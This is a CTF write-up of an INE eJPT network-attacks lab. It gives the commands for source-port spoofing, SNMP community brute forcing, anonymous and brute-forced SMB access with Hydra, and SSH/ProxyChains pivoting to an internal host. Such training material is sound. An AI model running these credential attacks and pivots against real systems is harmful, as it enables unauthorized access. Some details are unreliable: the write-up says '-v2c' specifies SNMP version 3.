# INE eJPT – Host & Network Penetration Testing

## Network-Based Attacks – CTF 1

**Author:** hero  
**Platform:** INE  
**Certification Path:** eJPT  
**Category:** Host & Network Penetration Testing  
**Module:** Network-Based Attacks  
**Lab:** CTF 1  
**Difficulty:** Practical Lab

---

## Table of Contents

1. Overview
2. Task 1 – Source Port Manipulation
3. Task 2 – SNMP Enumeration
4. Task 3 – Anonymous SMB Enumeration
5. Task 4 – Authentication to the Restricted SMB Share
6. Task 5 – Internal Network Access Through SSH Dynamic Port Forwarding
7. Task 6 – Accessing the Restricted Database Share
8. Tools Used
9. Key Takeaways
10. Assessment Results

---

## 1. Overview

This lab focused on network-based penetration testing techniques across two target machines:

- `target1.ine.local` – Perimeter host
- `target2.ine.local` – Internal file server

The assessment involved identifying exposed network services, manipulating source ports, enumerating SNMP information, accessing SMB shares, performing credential attacks, and establishing an SSH dynamic tunnel to pivot into an internal network.

The main objective was to enumerate the perimeter host, obtain valid credentials, use the compromised host as a pivot point, and access restricted resources on the internal server.

---

## 2. Task 1 – Source Port Manipulation

**Target:** `target1.ine.local`

### Hint

> Get the perimeter host to release its diagnostics token.

The hint suggested that a diagnostics service was running on a non-standard port and might reveal the first flag under specific connection conditions.

### Methodology

#### Step 1 – Initial Port Scanning

I started with a full TCP port scan to identify all exposed services:

```bash
nmap -p- -T4 -sV target1.ine.local
```

The scan revealed the following open ports:

- 22 – SSH
- 139 – NetBIOS
- 199 – Service identified by Nmap
- 445 – SMB
- 13337 – Custom service

Port `13337` was particularly interesting because the hint mentioned a diagnostics token.

#### Step 2 – Connecting to the Custom Service

I used Netcat to connect to the service:

```bash
nc target1.ine.local 13337
```

The service responded that connections were only accepted from a specific source port.

This indicated that the application was enforcing a source-port restriction.

#### Understanding Source Port Restrictions

When a client establishes a TCP connection, it uses two important port values:

- **Source port:** The port used by the connecting client.
- **Destination port:** The port on which the remote service is listening.

Normally, the operating system chooses an ephemeral source port automatically.

However, some services implement source-port-based access restrictions and only accept connections originating from a particular port.

This can sometimes be tested by manually specifying the client's source port.

#### Step 3 – Manipulating the Source Port

The service indicated that it expected traffic from source port `53`, commonly associated with DNS.

I attempted to reconnect using that source port:

```bash
nc -p 53 target1.ine.local 13337
```

The connection was accepted, and the service returned the diagnostics token containing the first flag.

<img width="1253" height="564" alt="flag1" src="https://github.com/user-attachments/assets/fe530f2c-ea5c-4d67-9aaf-6d3d3c9b41c5" />

**FLAG 1 – CAPTURED**

---

## 3. Task 2 – SNMP Enumeration

**Target:** `target1.ine.local`

### Hint

> Interrogate the host management layer.

The hint suggested investigating the host management service, which led me to examine SNMP.

### Methodology

#### Step 1 – Identifying the SNMP Service

The initial scan revealed port `199`, which Nmap identified as an SNMP-related service.

I decided to verify whether the standard SNMP UDP port was accessible:

```bash
nmap -p 161 -sV -sU target1.ine.local
```

The scan confirmed that UDP port `161` was open and identified SNMP version 3.

#### Step 2 – Discovering Community Strings

I attempted to enumerate SNMP community strings using Nmap's SNMP brute-force script:

```bash
nmap -sU -p 161 --script=snmp-brute target1.ine.local
```

The scan revealed a community string:

```text
mngt
```

This provided an important lead for further SNMP enumeration.

**Understanding SNMP Community Strings**

A community string is used as an authentication-like value in SNMPv1 and SNMPv2c to control access to management information.

It is important to distinguish this from SNMPv3, which supports authentication and privacy mechanisms through its user-based security model.

Therefore, a discovered community string should not automatically be treated as SNMPv3 credentials. The exact SNMP version and security configuration must be verified.

#### Step 3 – Enumerating SNMP Information

I used `snmpwalk` to query the SNMP management information:

```bash
snmpwalk -v2c -c mngt target1.ine.local .1.3.6.1.4.1.8072
```

The command components:

- `-v2c` – Specifies SNMP version 3.
- `-c mngt` – Supplies the community string argument.
- `target1.ine.local` – Target host.
- `.1.3.6.1.4.1.8072` – The OID subtree being queried.


#### Understanding OIDs

OID stands for **Object Identifier**.

An OID identifies a specific object or branch in the SNMP Management Information Base (MIB) tree.

The numeric structure represents a hierarchy of managed objects.

For example:

```text
.1.3.6.1.4.1
```

represents the enterprise-specific branch of the SNMP OID tree.

The queried subtree returned a large amount of management information. I reviewed the output and searched for the information containing the second flag.

The flag was successfully discovered within the SNMP enumeration results.

<img width="1229" height="660" alt="flag2" src="https://github.com/user-attachments/assets/37f49e65-cfbf-4d1a-90ea-29eba7774dff" />

**FLAG 2 – CAPTURED**

---

## 4. Task 3 – Anonymous SMB Enumeration

**Target:** `target1.ine.local`

### Hint

> Enumerate the host's file service without credentials.

The hint suggested that the SMB service might allow anonymous access.

### Methodology

#### Step 1 – Enumerating Available SMB Shares

I started by listing the available SMB shares:

```bash
smbclient -L //target1.ine.local
```

The output revealed two interesting shares:

```text
backup
public
```

The `public` share appeared to be accessible without authentication.

#### Step 2 – Accessing the Public Share

I connected to the public share using anonymous access:

```bash
smbclient //target1.ine.local/public -N
```

The `-N` option tells smbclient not to prompt for a password.

Once connected, I listed the available files:

```text
ls
```

The output revealed:

```text
notice_to_staff.txt
```

I downloaded the file:

```text
get notice_to_staff.txt
```

Then, I exited the SMB session:

```text
exit
```

#### Step 3 – Reviewing the Retrieved File

I read the downloaded file:

```bash
cat notice_to_staff.txt
```

The file contained the third flag and additional information indicating that the `backup` share required valid credentials.

This provided a direction for the next enumeration stage.

<img width="1241" height="489" alt="flag3" src="https://github.com/user-attachments/assets/38aa3744-fdcf-4abe-be90-c031a229d450" />

**FLAG 3 – CAPTURED**

---

## 5. Task 4 – Authentication to the Restricted SMB Share

**Target:** `target1.ine.local`

### Hint

The hint pointed toward the restricted `backup` directory, suggesting that valid credentials were required to access it.

### Methodology

#### Step 1 – Enumerating SMB Users

Before attempting a password attack, I wanted to identify valid usernames on the target.

I used Nmap's SMB user enumeration script:

```bash
nmap -p 445 -sV --script=smb-enum-users target1.ine.local
```

The enumeration revealed an interesting account:

```text
svc_backup
```

Since the account name suggested a relationship with the backup share, I decided to investigate it further.

#### Step 2 – Password Brute-Force Attack

I used Hydra with the Metasploit Unix password wordlist:

```bash
hydra -l svc_backup \
-P /usr/share/wordlists/metasploit/unix_password.txt \
target1.ine.local smb
```

Hydra successfully identified the following credentials:

```text
Username: svc_backup
Password: chocolate
```

#### Step 3 – Accessing the Backup Share

With valid credentials, I connected to the restricted SMB share:

```bash
smbclient //target1.ine.local/backup -U svc_backup%chocolate
```

I listed the available files:

```text
ls
```

The output revealed:

```text
backup_notes.txt
```

I downloaded the file:

```text
get backup_notes.txt
```

Then exited the SMB session:

```text
exit
```

#### Step 4 – Reviewing the Backup Notes

I read the downloaded file:

```bash
cat backup_notes.txt
```

The file revealed the fourth flag.

More importantly, it contained information about another internal host:

```text
target2.ine.local
```

The notes also indicated that:

- `target2.ine.local` was reachable through `target1.ine.local`.
- The `svc_backup` account was configured for SSH access.

This suggested that the compromised perimeter host could be used as a pivot point to reach the internal network.

<img width="1190" height="438" alt="flag4" src="https://github.com/user-attachments/assets/92b2db7b-d51d-4fe0-8d19-47bb6a43e82f" />

**FLAG 4 – CAPTURED**

---

## 6. Task 5 – Internal Network Access Through SSH Dynamic Port Forwarding

**Pivot Host:** `target1.ine.local`  
**Internal Target:** `target2.ine.local`

### Hint

The previous backup notes indicated that the internal server could be reached through the perimeter host using the `svc_backup` account.

The next objective was to access the internal SMB service from my attacking machine.

### Methodology

#### Step 1 – Verifying SSH Access to the Pivot Host

I first connected to the perimeter host using the credentials discovered earlier:

```bash
ssh svc_backup@target1.ine.local
```

Password:

```text
chocolate
```

The SSH connection was successful.

I then attempted to resolve the internal target:

```bash
ping target2.ine.local
```

However, the account show command not found.

This did not necessarily mean that the internal host was unreachable. I needed another way to verify name resolution.

#### Step 2 – Checking Internal DNS Resolution

I used `getent` to query the system's configured name service:

```bash
getent hosts target2.ine.local
```

The command successfully returned the internal IP address associated with `target2.ine.local`.

This confirmed that the hostname could be resolved from the pivot host.

#### Understanding the Pivoting Concept

At this stage, I had access to the perimeter host, but the internal file server was not directly accessible from my attacking machine.

This is where network pivoting becomes useful.

**Pivoting** is a technique that allows an attacker to use a compromised or accessible machine as an intermediate point to reach another network or host that cannot be accessed directly.

In this scenario:

```text
Attacking Machine
       |
       | SSH Connection
       |
       v
target1.ine.local
(Pivot Host)
       |
       | Internal Network
       |
       v
target2.ine.local
(Internal File Server)
```

Instead of connecting directly to the internal server, I would establish an SSH dynamic tunnel through `target1.ine.local`.

#### Step 3 – Establishing an SSH Dynamic SOCKS Tunnel

On my local attacking machine, I opened a new terminal and executed:

```bash
ssh -D 2222 svc_backup@target1.ine.local
```

After entering the password, SSH established a dynamic SOCKS proxy on local port `2222`.

**Understanding the `-D` Option**

The `-D` option enables dynamic application-level port forwarding.

It creates a local SOCKS proxy that forwards supported application traffic through the SSH connection.

In this case:

- `127.0.0.1:2222` – Local SOCKS proxy endpoint.
- `target1.ine.local` – SSH pivot host.
- `svc_backup` – SSH account used for the tunnel.

Unlike local port forwarding with `-L`, dynamic forwarding does not require specifying one remote destination port in advance.

Applications configured to use the SOCKS proxy can connect to different internal destinations through the pivot host.

#### Step 4 – Configuring ProxyChains

To route command-line tools through the SSH SOCKS proxy, I configured ProxyChains.

I opened the configuration file:

```bash
 vi /etc/proxychains4.conf
```

Depending on the Kali installation, the configuration file may also be named:

```text
/etc/proxychains.conf
```

Inside the configuration file, I located the chain settings.

I enabled:

```text
dynamic_chain
```

By removing the `#` comment character:

```text
dynamic_chain
```

I also disabled:

```text
strict_chain
```

By adding a `#` before it:

```text
#strict_chain
```

**Understanding dynamic_chain and strict_chain**

- `dynamic_chain`: Uses available proxies in the configured list and skips proxies that are unavailable.
- `strict_chain`: Requires every configured proxy to be available and follows the exact configured order.

Since I was using a single SOCKS proxy, `dynamic_chain` was suitable for this setup.

#### Step 5 – Enabling Proxy DNS

I checked the `proxy_dns` setting.

When enabled, ProxyChains handles DNS requests through its proxy mechanism rather than allowing applications to resolve target hostnames directly through the local DNS configuration.

This is important when accessing internal hostnames that are only resolvable from the pivot network.

#### Step 6 – Adding the SOCKS Proxy

At the end of the configuration file, I added:

```text
socks5 127.0.0.1 2222
```

This configured ProxyChains to use the local SOCKS5 proxy created by SSH.

I saved the file and exited Vim:

```text
:wq
```

#### Step 7 – Verifying the Tunnel

I checked whether the local SOCKS port was listening:

```bash
ss -lntp
```

The output showed the local listening endpoint:

```text
127.0.0.1:2222
```

This indicated that the SSH dynamic forwarding listener was active.

I then tested internal hostname resolution through ProxyChains:

```bash
proxychains getent hosts target2.ine.local
```

The command successfully resolved the internal hostname.

This confirmed that the proxy configuration was working for the tested request.

#### Step 8 – Enumerating Internal SMB Shares

With the tunnel established, I started enumerating SMB shares on the internal server.

I used ProxyChains to route the SMB connection through the SSH tunnel:

```bash
proxychains smbclient -L //IP-TARGET2 -N
```

I replaced `IP-TARGET2` with the internal IP address discovered earlier.

The output revealed two interesting shares:

```text
sql-backups
Dropbox
```

I decided to investigate the `Dropbox` share first because it was accessible without authentication.

#### Step 9 – Accessing the Dropbox Share

I connected to the share through ProxyChains:

```bash
proxychains smbclient //IP-TARGET2/Dropbox -N
```

I listed its contents:

```text
ls
```

The output revealed:

```text
README.txt
```

I downloaded the file:

```text
get README.txt
```

Then exited the SMB session:

```text
exit
```

I reviewed its contents locally:

```bash
cat README.txt
```

The file revealed the fifth flag and additional information containing credentials associated with the database backup share.

<img width="1243" height="622" alt="flag5" src="https://github.com/user-attachments/assets/3aca1709-049b-4341-b1b6-f20e80f6f88b" />

**FLAG 5 – CAPTURED**

---

## 7. Task 6 – Accessing the Restricted Database Share

**Target:** `target2.ine.local`

### Hint

The hint suggested that the objective was not to access a database service directly, but to access a restricted file share containing database-related files.

The previous `README.txt` file had already revealed credentials that could be used to access the `sql-backups` share.

### Methodology

#### Step 1 – Understanding the Objective

At this stage, I already had:

- An active SSH dynamic tunnel through `target1.ine.local`.
- A working ProxyChains configuration.
- The internal IP address of `target2.ine.local`.
- Credentials discovered from the previous SMB enumeration stage.

The next step was to authenticate to the restricted database backup share.

#### Step 2 – Accessing the SQL Backups Share

I used ProxyChains to route the SMB connection through the existing SSH tunnel.

```bash
proxychains smbclient //IP-TARGET2/sql-backups -U db_admin
```

When prompted, I supplied the password discovered in `README.txt`:

```text
Sql!Backup2024
```

Alternatively, the credentials could be supplied directly:

```bash
proxychains smbclient //IP-TARGET2/sql-backups -U 'db_admin%Sql!Backup2024'
```

#### Step 3 – Retrieving the Database Backup File

After successful authentication, I listed the available files:

```text
ls
```

The output revealed:

```text
db_export.txt
```

I downloaded the file:

```text
get db_export.txt
```

Then exited the SMB session:

```text
exit
```

#### Step 4 – Retrieving Flag 6

I read the downloaded file:

```bash
cat db_export.txt
```

The file contained the sixth flag.

This completed the internal network enumeration and access process.

<img width="1258" height="668" alt="flag6" src="https://github.com/user-attachments/assets/fd351718-9a55-4388-ab1d-5463f637fea5" />

**FLAG 6 – CAPTURED**

---

## 8. Tools Used

| Tool | Purpose |
|---|---|
| Nmap | Port scanning, service detection, SNMP and SMB enumeration |
| Netcat | Connecting to the custom diagnostics service using a specified source port |
| SNMPWalk | Enumerating SNMP management information |
| Hydra | Performing SMB credential brute-force testing |
| SMBClient | Enumerating and accessing SMB shares |
| SSH | Establishing access to the pivot host |
| SSH Dynamic Forwarding | Creating a local SOCKS proxy for network pivoting |
| ProxyChains | Routing applications through the SSH SOCKS tunnel |
| getent | Resolving internal hostnames |
| ss | Verifying the local SOCKS proxy listener |
| Linux CLI | File retrieval and inspection |

---

## 9. Key Takeaways

1. **Source Port Manipulation:** Learned how some network services enforce source-port restrictions and how specifying a client source port can affect access.

2. **SNMP Enumeration:** Practiced identifying SNMP services, investigating community strings, and enumerating management information through OIDs.

3. **Anonymous SMB Access:** Learned how to identify accessible SMB shares and retrieve files without valid credentials.

4. **SMB User Enumeration:** Used Nmap to identify valid SMB accounts before performing targeted credential testing.

5. **Credential Discovery:** Used Hydra to identify valid credentials for a restricted SMB share.

6. **Network Pivoting:** Understood how an accessible perimeter host can be used as an intermediate point to reach internal network resources.

7. **SSH Dynamic Port Forwarding:** Learned how the SSH `-D` option creates a local SOCKS proxy for forwarding traffic through a pivot host.

8. **ProxyChains:** Configured ProxyChains to route command-line applications through an SSH SOCKS tunnel.

9. **Internal Network Enumeration:** Successfully enumerated and accessed SMB shares on an internal server that was reachable through the pivot host.

10. **Credential Reuse and Lateral Movement:** Used information discovered on one share to access another restricted resource on the internal server.

---

## 10. Assessment Results

| Task | Target | Technique | Result |
|---|---|---|---|
| Task 1 | target1.ine.local | Source Port Manipulation | Captured |
| Task 2 | target1.ine.local | SNMP Enumeration | Captured |
| Task 3 | target1.ine.local | Anonymous SMB Enumeration | Captured |
| Task 4 | target1.ine.local | SMB User Enumeration and Password Attack | Captured |
| Task 5 | target2.ine.local | SSH Dynamic Port Forwarding and Network Pivoting | Captured |
| Task 6 | target2.ine.local | Authenticated SMB Access | Captured |

**6 / 6 FLAGS CAPTURED – LAB COMPLETED**

**Author: hero**
